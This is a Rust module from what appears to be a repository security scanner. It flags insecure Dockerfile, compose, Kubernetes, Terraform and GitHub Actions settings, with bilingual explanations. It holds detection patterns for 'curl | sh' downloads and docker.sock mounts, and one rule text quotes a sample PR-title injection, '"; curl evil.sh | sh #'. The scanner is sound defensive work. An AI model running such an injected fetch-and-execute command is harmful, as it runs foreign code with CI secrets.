//! Ошибки настройки инфраструктуры: Dockerfile, docker-compose, Kubernetes, Terraform и GitHub Actions.
//! Находки того же вида, что и у [`crate::misconfig`] (`kind = "config"`): не секрет, а настройка,
//! из-за которой контейнер, сервер или CI можно взломать.

use std::sync::LazyLock;

use regex::Regex;

use crate::model::{Finding, Severity};

struct Info {
    id: &'static str,
    title: &'static str,
    title_ru: &'static str,
    ru: &'static str,
    en: &'static str,
    action_ru: &'static str,
    action_en: &'static str,
}

static INFO: &[Info] = &[
    Info { id: "repoguard-docker-root", title: "Container runs as root", title_ru: "Контейнер работает от root",
        ru: "В Dockerfile нет команды USER, поэтому программа в контейнере работает от root. Если её взломают, у атакующего будут полные права в контейнере и больше шансов выбраться на сервер. Добавь в конце `RUN adduser -D app` (или `useradd`) и `USER app`.",
        en: "The Dockerfile has no USER instruction, so the app runs as root. If it is compromised, the attacker gets full rights in the container and a better chance to escape to the host. Add `RUN adduser -D app` (or `useradd`) and `USER app` at the end.",
        action_ru: "Запускать контейнер не от root: добавить USER", action_en: "Run the container as a non-root USER" },
    Info { id: "repoguard-docker-latest", title: "Base image without a pinned version", title_ru: "Образ без версии",
        ru: "Базовый образ без версии (или `:latest`): каждая сборка может взять другой образ, в том числе сломанный или подменённый. Укажи версию, например `node:20-alpine`, а лучше ещё и digest `@sha256:…`.",
        en: "The base image has no version (or `:latest`): every build may pull a different, possibly broken or tampered image. Pin a version such as `node:20-alpine`, ideally with an `@sha256:…` digest.",
        action_ru: "Указать версию базового образа", action_en: "Pin the base image version" },
    Info { id: "repoguard-docker-secret-env", title: "Secret baked into the image", title_ru: "Секрет зашит в образ",
        ru: "Секрет задан через ENV или ARG прямо в Dockerfile: он остаётся в слоях образа, и его видит любой, кто скачал образ (`docker history`). Передавай секреты при запуске (`docker run -e`, secrets в compose/Kubernetes) или через `RUN --mount=type=secret`.",
        en: "A secret is set with ENV or ARG in the Dockerfile: it stays in the image layers and anyone who pulls the image can read it (`docker history`). Pass secrets at runtime (`docker run -e`, compose/Kubernetes secrets) or use `RUN --mount=type=secret`.",
        action_ru: "Убрать секрет из Dockerfile и сменить его", action_en: "Remove the secret from the Dockerfile and rotate it" },
    Info { id: "repoguard-docker-curl-pipe", title: "Script from the internet piped into a shell", title_ru: "Скрипт из интернета сразу в оболочку",
        ru: "Скрипт скачивается и сразу выполняется (`curl … | sh`): если сайт взломают или подменят ответ, в образ попадёт чужой код. Скачай файл, проверь контрольную сумму (`sha256sum -c`) и только потом запускай.",
        en: "A script is downloaded and executed right away (`curl … | sh`): if the site is compromised or the response is tampered with, foreign code ends up in the image. Download it, verify a checksum (`sha256sum -c`), then run it.",
        action_ru: "Проверять контрольную сумму скачанного скрипта", action_en: "Verify the checksum of downloaded scripts" },
    Info { id: "repoguard-container-privileged", title: "Privileged container", title_ru: "Контейнер с полными правами",
        ru: "Контейнер запускается в привилегированном режиме (или с доступом к docker.sock / сети и процессам сервера): взлом контейнера = взлом всего сервера. Убери `privileged: true`, `hostNetwork`, `hostPID` и монтирование `/var/run/docker.sock`.",
        en: "The container runs privileged (or with docker.sock / host network or PID access): compromising it means compromising the whole host. Remove `privileged: true`, `hostNetwork`, `hostPID` and the `/var/run/docker.sock` mount.",
        action_ru: "Убрать привилегированный режим контейнера", action_en: "Drop privileged mode from the container" },
    Info { id: "repoguard-container-root", title: "Container allowed to run as root", title_ru: "Контейнеру разрешён root",
        ru: "В манифесте контейнер запускается от root (`runAsUser: 0`) или может повысить права (`allowPrivilegeEscalation: true`). Укажи `runAsNonRoot: true` и `allowPrivilegeEscalation: false`.",
        en: "The manifest runs the container as root (`runAsUser: 0`) or allows privilege escalation (`allowPrivilegeEscalation: true`). Set `runAsNonRoot: true` and `allowPrivilegeEscalation: false`.",
        action_ru: "Запретить контейнеру root и повышение прав", action_en: "Forbid root and privilege escalation in the container" },
    Info { id: "repoguard-compose-db-exposed", title: "Database port open to the network", title_ru: "Порт базы данных открыт в сеть",
        ru: "Порт базы данных (PostgreSQL, MySQL, MongoDB, Redis, Elasticsearch) проброшен на все адреса сервера: базу будут сканировать и подбирать пароль из интернета. Пробрасывай на `127.0.0.1:порт:порт` или не пробрасывай вовсе — приложение в той же сети compose и так её видит.",
        en: "A database port (PostgreSQL, MySQL, MongoDB, Redis, Elasticsearch) is published on all host addresses, so the internet will scan it and guess the password. Bind it to `127.0.0.1:port:port` or don't publish it: services in the same compose network can reach it anyway.",
        action_ru: "Закрыть порт базы данных от внешней сети", action_en: "Stop publishing the database port to the network" },
    Info { id: "repoguard-tf-open-ingress", title: "Admin or database port open to the internet", title_ru: "Порт управления или базы открыт в интернет",
        ru: "Правило файрвола пускает весь интернет (`0.0.0.0/0`) на порт SSH, RDP или базы данных. Разреши доступ только со своих адресов или через VPN/bastion.",
        en: "A firewall rule lets the whole internet (`0.0.0.0/0`) reach an SSH, RDP or database port. Allow only your own addresses, or go through a VPN/bastion.",
        action_ru: "Ограничить доступ к порту своими адресами", action_en: "Restrict the port to your own addresses" },
    Info { id: "repoguard-tf-public-storage", title: "Public cloud storage or database", title_ru: "Хранилище или база доступны всем",
        ru: "Бакет открыт на чтение всем (`public-read`) или база доступна из интернета (`publicly_accessible = true`). Убери публичный доступ; файлы для сайта раздавай через CDN с подписанными ссылками.",
        en: "A bucket is world-readable (`public-read`) or a database is reachable from the internet (`publicly_accessible = true`). Remove public access; serve site files through a CDN with signed URLs.",
        action_ru: "Закрыть публичный доступ к хранилищу или базе", action_en: "Remove public access from the storage or database" },
    Info { id: "repoguard-tf-unencrypted", title: "Storage encryption disabled", title_ru: "Шифрование хранилища выключено",
        ru: "Шифрование диска, базы или хранилища явно выключено. Включи его (`encrypted = true`, `storage_encrypted = true`): это бесплатно и защищает данные при утечке снимков и бэкапов.",
        en: "Disk, database or storage encryption is explicitly disabled. Turn it on (`encrypted = true`, `storage_encrypted = true`): it is free and protects data if snapshots or backups leak.",
        action_ru: "Включить шифрование хранилища", action_en: "Enable storage encryption" },
    Info { id: "repoguard-gha-pr-target-checkout", title: "pull_request_target runs code from the PR", title_ru: "pull_request_target запускает код из чужого PR",
        ru: "Workflow запускается на `pull_request_target` (с доступом к секретам и правом записи) и забирает код из PR. Любой, кто откроет PR из форка, выполнит свой код с твоими секретами. Используй `pull_request`, или не делай checkout кода PR в этом workflow.",
        en: "The workflow runs on `pull_request_target` (with secrets and write access) and checks out the PR code. Anyone opening a PR from a fork runs their code with your secrets. Use `pull_request`, or don't check out PR code in this workflow.",
        action_ru: "Не запускать код из PR в pull_request_target", action_en: "Don't run PR code under pull_request_target" },
    Info { id: "repoguard-gha-script-injection", title: "Untrusted input in a workflow script", title_ru: "Текст из PR или issue подставляется в команду",
        ru: "В `run:` подставляется текст, который пишет любой человек (заголовок или текст PR/issue, имя ветки, комментарий). Название вида `\"; curl evil.sh | sh #` выполнится на раннере с твоими секретами. Передай значение через `env:` и используй `\"$VAR\"` в скрипте.",
        en: "`run:` interpolates text anyone can write (PR/issue title or body, branch name, comment). A title like `\"; curl evil.sh | sh #` runs on the runner with your secrets. Pass the value through `env:` and use `\"$VAR\"` in the script.",
        action_ru: "Передавать текст из PR/issue в скрипт через env", action_en: "Pass PR/issue text to scripts via env" },
    Info { id: "repoguard-gha-unpinned-action", title: "Action pinned to a branch", title_ru: "Action без закреплённой версии",
        ru: "Сторонний action подключён по ветке (`@main`, `@master`): его автор (или тот, кто его взломает) может изменить код, и он сразу выполнится в твоём CI с секретами. Укажи тег версии, а лучше полный SHA коммита.",
        en: "A third-party action is referenced by branch (`@main`, `@master`): its author (or whoever compromises it) can change the code and it runs in your CI with your secrets right away. Pin a version tag, ideally a full commit SHA.",
        action_ru: "Закрепить версию стороннего action", action_en: "Pin third-party actions to a version" },
    Info { id: "repoguard-gha-write-all", title: "Workflow token has full write access", title_ru: "У токена workflow полный доступ на запись",
        ru: "`permissions: write-all` даёт токену право менять код, релизы и настройки. Укажи только нужные права, например `permissions: { contents: read }`.",
        en: "`permissions: write-all` lets the token change code, releases and settings. Grant only what is needed, for example `permissions: { contents: read }`.",
        action_ru: "Сузить права токена workflow", action_en: "Narrow the workflow token permissions" },
];

fn info(id: &str) -> &'static Info {
    INFO.iter().find(|i| i.id == id).expect("known infra rule")
}

fn finding(id: &str, severity: Severity, path: &str, line: usize, shown: &str) -> Finding {
    let i = info(id);
    crate::misconfig::make(id, i.title, severity, path, line, shown, i.ru, i.en)
}

pub fn title_ru(rule_id: &str) -> Option<&'static str> {
    INFO.iter().find(|i| i.id == rule_id).map(|i| i.title_ru)
}

/// Короткое действие для блока «Что сделать сначала».
pub fn action_text(f: &Finding) -> Option<(String, String)> {
    let i = INFO.iter().find(|i| i.id == f.rule_id)?;
    let at = if f.line > 0 { format!("{}:{}", f.file, f.line) } else { f.file.clone() };
    Some((format!("{} ({at})", i.action_ru), format!("{} ({at})", i.action_en)))
}

fn re(p: &str) -> Regex {
    Regex::new(p).expect("infra regex")
}

fn line_of(content: &str, offset: usize) -> usize {
    content[..offset].matches('\n').count() + 1
}

fn shorten(s: &str) -> String {
    let t = s.split_whitespace().collect::<Vec<_>>().join(" ");
    if t.chars().count() > 120 { format!("{}…", t.chars().take(120).collect::<String>()) } else { t }
}

pub fn is_dockerfile(path: &str) -> bool {
    let name = path.rsplit('/').next().unwrap_or(path).to_ascii_lowercase();
    name == "dockerfile" || name.starts_with("dockerfile.") || name.ends_with(".dockerfile") || name == "containerfile"
}

fn is_compose(path: &str) -> bool {
    let name = path.rsplit('/').next().unwrap_or(path).to_ascii_lowercase();
    (name.starts_with("docker-compose") || name.starts_with("compose")) && (name.ends_with(".yml") || name.ends_with(".yaml"))
}

fn is_workflow(path: &str) -> bool {
    let lower = path.to_ascii_lowercase();
    lower.contains(".github/workflows/") && (lower.ends_with(".yml") || lower.ends_with(".yaml"))
}

/// Проверки, которым достаточно одного файла.
pub fn scan_file(path: &str, content: &str) -> Vec<Finding> {
    if path.contains("node_modules/") || path.contains("/vendor/") || content.len() > 1_000_000 {
        return Vec::new();
    }
    let lower = path.to_ascii_lowercase();
    if is_dockerfile(path) {
        return dockerfile(path, content);
    }
    if is_workflow(path) {
        return workflow(path, content);
    }
    let mut out = Vec::new();
    if is_compose(path) {
        out.extend(compose(path, content));
    }
    if (lower.ends_with(".yml") || lower.ends_with(".yaml")) && !is_compose(path) && content.contains("apiVersion:") {
        out.extend(kubernetes(path, content));
    }
    if lower.ends_with(".tf") {
        out.extend(terraform(path, content));
    }
    out
}

// ---------------------------------------------------------------- Dockerfile

fn dockerfile(path: &str, content: &str) -> Vec<Finding> {
    static FROM: LazyLock<Regex> = LazyLock::new(|| re(r"(?im)^\s*FROM\s+(?:--platform=\S+\s+)?(\S+)(?:\s+AS\s+(\S+))?"));
    static USER: LazyLock<Regex> = LazyLock::new(|| re(r"(?im)^\s*USER\s+(\S+)"));
    static ENV: LazyLock<Regex> = LazyLock::new(|| {
        re(r#"(?im)^[ \t]*(?:ENV|ARG)[ \t]+([A-Za-z_][A-Za-z0-9_]*)(?:[ \t]*=[ \t]*|[ \t]+)("[^"\n]*"|'[^'\n]*'|[^\s"'\\]+)"#)
    });
    static PIPE: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)\b(?:curl|wget)\b[^|\n]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh|python3?)\b"));
    let mut out = Vec::new();
    let froms: Vec<_> = FROM.captures_iter(content).collect();
    let stages: Vec<String> = froms.iter().filter_map(|c| c.get(2).map(|m| m.as_str().to_ascii_lowercase())).collect();
    for c in &froms {
        let image = c.get(1).expect("image");
        let name = image.as_str();
        // Ссылка на свою стадию сборки, scratch и подстановки ARG — не образ из реестра
        if stages.contains(&name.to_ascii_lowercase()) || name == "scratch" || name.contains('$') || name.contains("@sha256:") {
            continue;
        }
        let last = name.rsplit('/').next().unwrap_or(name);
        if !last.contains(':') || last.ends_with(":latest") {
            out.push(finding("repoguard-docker-latest", Severity::Low, path, line_of(content, image.start()), name));
        }
    }
    // Последняя стадия — то, что реально запускается
    if let Some(last) = froms.last() {
        let tail = &content[last.get(0).expect("from").start()..];
        let user = USER.captures_iter(tail).last().map(|c| c[1].to_ascii_lowercase());
        let base = last[1].to_ascii_lowercase();
        // distroless :nonroot и образы, где USER уже задан в базе, — без находки
        let nonroot_base = base.contains("nonroot");
        let root = match user.as_deref() {
            None => !nonroot_base && base != "scratch",
            Some(u) => u == "root" || u == "0" || u.starts_with("0:") || u.starts_with("root:"),
        };
        // .devcontainer — окружение разработчика в VS Code/Codespaces, а не сервер
        if root && !path.to_ascii_lowercase().contains(".devcontainer/") {
            out.push(finding("repoguard-docker-root", Severity::Medium, path, line_of(content, last.get(0).expect("from").start()), &shorten(&last[0])));
        }
    }
    for c in ENV.captures_iter(content) {
        let name = &c[1];
        let value = c[2].trim_matches(['"', '\'']);
        if !secret_name(name) || value.is_empty() || value.contains('$') || crate::detect::is_template_value(value)
            || value.len() < 6 || ["true", "false", "none", "null", "changeme"].contains(&value.to_ascii_lowercase().as_str()) {
            continue;
        }
        let shown = format!("{name}={}", crate::util::mask(value));
        out.push(finding("repoguard-docker-secret-env", Severity::High, path, line_of(content, c.get(0).expect("env").start()), &shown));
    }
    for m in PIPE.find_iter(content) {
        out.push(finding("repoguard-docker-curl-pipe", Severity::Low, path, line_of(content, m.start()), &shorten(m.as_str())));
    }
    out
}

/// Имя переменной с секретом: PASSWORD, SECRET, *_TOKEN, *_API_KEY (но не PUBLIC_KEY и не *_KEY_ID).
fn secret_name(name: &str) -> bool {
    let n = name.to_ascii_uppercase();
    crate::misconfig::is_secret_var(&n)
        || (["_TOKEN", "_API_KEY", "APIKEY", "_ACCESS_KEY", "_AUTH_KEY", "_PAT"].iter().any(|s| n.ends_with(s))
            && !n.contains("PUBLIC") && !n.contains("PUBLISHABLE"))
}

// ---------------------------------------------------------------- docker-compose

fn compose(path: &str, content: &str) -> Vec<Finding> {
    static PRIV: LazyLock<Regex> = LazyLock::new(|| re(r"(?m)^\s*(privileged:\s*true|network_mode:\s*['\x22]?host['\x22]?|pid:\s*['\x22]?host['\x22]?|-\s*['\x22]?/var/run/docker\.sock:[^\s'\x22]*)"));
    static PORT: LazyLock<Regex> = LazyLock::new(|| re(r#"(?m)^\s*-\s*["']?((?:0\.0\.0\.0:)?(\d{2,5}):(5432|3306|27017|6379|9200|5984|11211|1433|9042|8086)(?:/tcp)?)["']?\s*$"#));
    let mut out = Vec::new();
    for c in PRIV.captures_iter(content) {
        let m = c.get(1).expect("priv");
        let sev = if m.as_str().contains("docker.sock") || m.as_str().starts_with("privileged") { Severity::High } else { Severity::Medium };
        out.push(finding("repoguard-container-privileged", sev, path, line_of(content, m.start()), m.as_str()));
    }
    for c in PORT.captures_iter(content) {
        let m = c.get(1).expect("port");
        out.push(finding("repoguard-compose-db-exposed", Severity::Medium, path, line_of(content, m.start()), m.as_str()));
    }
    out
}

// ---------------------------------------------------------------- Kubernetes

fn kubernetes(path: &str, content: &str) -> Vec<Finding> {
    static KIND: LazyLock<Regex> = LazyLock::new(|| re(r"(?m)^kind:\s*(Pod|Deployment|StatefulSet|DaemonSet|Job|CronJob|ReplicaSet)\s*$"));
    static PRIV: LazyLock<Regex> = LazyLock::new(|| re(r"(?m)^\s*(privileged:\s*true|hostNetwork:\s*true|hostPID:\s*true|hostIPC:\s*true|path:\s*/var/run/docker\.sock)\s*$"));
    static ROOT: LazyLock<Regex> = LazyLock::new(|| re(r"(?m)^\s*(runAsUser:\s*0|allowPrivilegeEscalation:\s*true|runAsNonRoot:\s*false)\s*$"));
    if !KIND.is_match(content) {
        return Vec::new();
    }
    let mut out = Vec::new();
    for c in PRIV.captures_iter(content) {
        let m = c.get(1).expect("priv");
        out.push(finding("repoguard-container-privileged", Severity::High, path, line_of(content, m.start()), m.as_str()));
    }
    for c in ROOT.captures_iter(content) {
        let m = c.get(1).expect("root");
        out.push(finding("repoguard-container-root", Severity::Medium, path, line_of(content, m.start()), m.as_str()));
    }
    out
}

// ---------------------------------------------------------------- Terraform

fn terraform(path: &str, content: &str) -> Vec<Finding> {
    // `\b` только после слов: после закрывающей кавычки границы слова нет
    static BLOCK: LazyLock<Regex> = LazyLock::new(|| re(r"(?m)^\s*(?:(?:ingress|security_rule)\b|resource\s+\x22(?:aws_security_group_rule|aws_vpc_security_group_ingress_rule|google_compute_firewall|azurerm_network_security_rule)\x22)[^{\n]*\{"));
    static OPEN: LazyLock<Regex> = LazyLock::new(|| re(r#"0\.0\.0\.0/0|::/0|"\*"|source_address_prefix\s*=\s*"(?:\*|Internet)""#));
    static PORTS: LazyLock<Regex> = LazyLock::new(|| re(r#"(?:from_port|to_port|port|destination_port_range|ports)\s*=\s*\[?\s*"?(\d+)(?:-(\d+))?"?"#));
    static PUBLIC: LazyLock<Regex> = LazyLock::new(|| re(r#"(?m)^\s*(acl\s*=\s*"public-read(?:-write)?"|publicly_accessible\s*=\s*true|block_public_acls\s*=\s*false|restrict_public_buckets\s*=\s*false)"#));
    static UNENC: LazyLock<Regex> = LazyLock::new(|| re(r"(?m)^\s*((?:encrypted|storage_encrypted|encryption_enabled|enable_encryption)\s*=\s*false)"));
    let mut out = Vec::new();
    for b in BLOCK.find_iter(content) {
        let body = block_body(&content[b.end()..]);
        if !OPEN.is_match(body) || body.to_ascii_lowercase().contains("egress") || body.contains("Outbound") {
            continue;
        }
        // `ports = ["0-65535"]` (GCP) — диапазон из двух чисел
        let ports: Vec<u32> = PORTS.captures_iter(body)
            .flat_map(|c| [c.get(1), c.get(2)].into_iter().flatten().filter_map(|m| m.as_str().parse().ok()).collect::<Vec<u32>>())
            .collect();
        let risky = [22u32, 3389, 3306, 5432, 1433, 27017, 6379, 9200, 5984, 11211];
        // from_port = 0 / to_port = 65535 — открыто всё, в том числе SSH
        let all = (ports.len() >= 2 && ports.iter().min() == Some(&0) && ports.iter().max().is_some_and(|m| *m >= 65535))
            || { let b = body.split_whitespace().collect::<String>(); b.contains("protocol=\"-1\"") || b.contains("protocol=\"all\"") };
        let hit = all || ports.iter().any(|p| risky.contains(p))
            || ports.chunks(2).any(|w| w.len() == 2 && w[0] <= w[1] && w[1] - w[0] < 65535 && risky.iter().any(|r| (w[0]..=w[1]).contains(r)));
        if hit {
            let open = OPEN.find(body).map(|m| m.as_str()).unwrap_or("0.0.0.0/0");
            let what = format!("{} ← {open}", if all { "все порты".to_string() } else { ports.iter().map(u32::to_string).collect::<Vec<_>>().join("–") });
            // `^\s*` захватывает и пустые строки перед блоком: строка — там, где начинается слово
            let start = b.start() + (b.as_str().len() - b.as_str().trim_start().len());
            out.push(finding("repoguard-tf-open-ingress", Severity::High, path, line_of(content, start), &what));
        }
    }
    for c in PUBLIC.captures_iter(content) {
        let m = c.get(1).expect("public");
        out.push(finding("repoguard-tf-public-storage", Severity::High, path, line_of(content, m.start()), &shorten(m.as_str())));
    }
    for c in UNENC.captures_iter(content) {
        let m = c.get(1).expect("unenc");
        out.push(finding("repoguard-tf-unencrypted", Severity::Medium, path, line_of(content, m.start()), &shorten(m.as_str())));
    }
    out
}

/// Тело блока в фигурных скобках (без вложенного разбора строк — для HCL этого достаточно).
fn block_body(s: &str) -> &str {
    let mut depth = 1;
    for (i, ch) in s.char_indices() {
        match ch {
            '{' => depth += 1,
            '}' => {
                depth -= 1;
                if depth == 0 {
                    return &s[..i];
                }
            }
            _ => {}
        }
    }
    s
}

// ---------------------------------------------------------------- GitHub Actions

fn workflow(path: &str, content: &str) -> Vec<Finding> {
    static PR_TARGET: LazyLock<Regex> = LazyLock::new(|| re(r"(?m)^\s*(?:on:\s*\[?[^\n]*\bpull_request_target\b|pull_request_target\s*:|-\s*pull_request_target\b)"));
    static PR_REF: LazyLock<Regex> = LazyLock::new(|| re(r"ref:\s*\$\{\{\s*(?:github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref)|refs/pull/\$\{\{"));
    static INJECT: LazyLock<Regex> = LazyLock::new(|| {
        re(r"\$\{\{\s*(github\.event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body|head\.ref|head\.label|head\.repo\.default_branch)|comment\.body|review\.body|review_comment\.body|discussion\.(?:title|body)|pages\.[^}]*\.page_name|head_commit\.(?:message|author\.(?:name|email))|commits\[[^\]]*\]\.(?:message|author\.(?:name|email))|workflow_run\.head_branch|workflow_run\.head_commit\.message)|github\.head_ref)\s*\}\}")
    });
    static USES: LazyLock<Regex> = LazyLock::new(|| re(r"(?m)^\s*-?\s*uses:\s*['\x22]?([\w.-]+/[\w./-]+)@(main|master|dev|develop|latest|HEAD|trunk)['\x22]?\s*$"));
    static WRITE_ALL: LazyLock<Regex> = LazyLock::new(|| re(r"(?m)^\s*permissions:\s*write-all\s*$"));
    let mut out = Vec::new();
    if PR_TARGET.is_match(content) {
        if let Some(m) = PR_REF.find(content) {
            out.push(finding("repoguard-gha-pr-target-checkout", Severity::Critical, path, line_of(content, m.start()), &shorten(m.as_str())));
        }
    }
    // Подстановка ${{ }} опасна только внутри run: (и script: у actions/github-script)
    let mut in_run = false;
    let mut run_indent = 0usize;
    let mut offset = 0usize;
    for line in content.split_inclusive('\n') {
        let indent = line.len() - line.trim_start().len();
        let t = line.trim_start();
        if in_run && !t.trim().is_empty() && indent <= run_indent {
            in_run = false;
        }
        let starts = t.starts_with("run:") || t.starts_with("- run:") || t.starts_with("script:");
        if starts {
            in_run = true;
            run_indent = indent;
        }
        if in_run {
            for c in INJECT.captures_iter(line) {
                let expr = &c[1];
                out.push(finding("repoguard-gha-script-injection", Severity::High, path, line_of(content, offset + c.get(0).expect("expr").start()), &format!("${{{{ {expr} }}}}")));
            }
        }
        offset += line.len();
    }
    for c in USES.captures_iter(content) {
        let action = &c[1];
        // Свои actions организации GitHub и локальные — не сторонний код
        // dtolnay/rust-toolchain: ветка — это выбор версии Rust, так задумано автором
        if action.starts_with("actions/") || action.starts_with("github/") || action.starts_with("./") || action == "dtolnay/rust-toolchain" {
            continue;
        }
        let m = c.get(0).expect("uses");
        out.push(finding("repoguard-gha-unpinned-action", Severity::Low, path, line_of(content, m.start()), &format!("{action}@{}", &c[2])));
    }
    for m in WRITE_ALL.find_iter(content) {
        out.push(finding("repoguard-gha-write-all", Severity::Medium, path, line_of(content, m.start()), "permissions: write-all"));
    }
    out
}
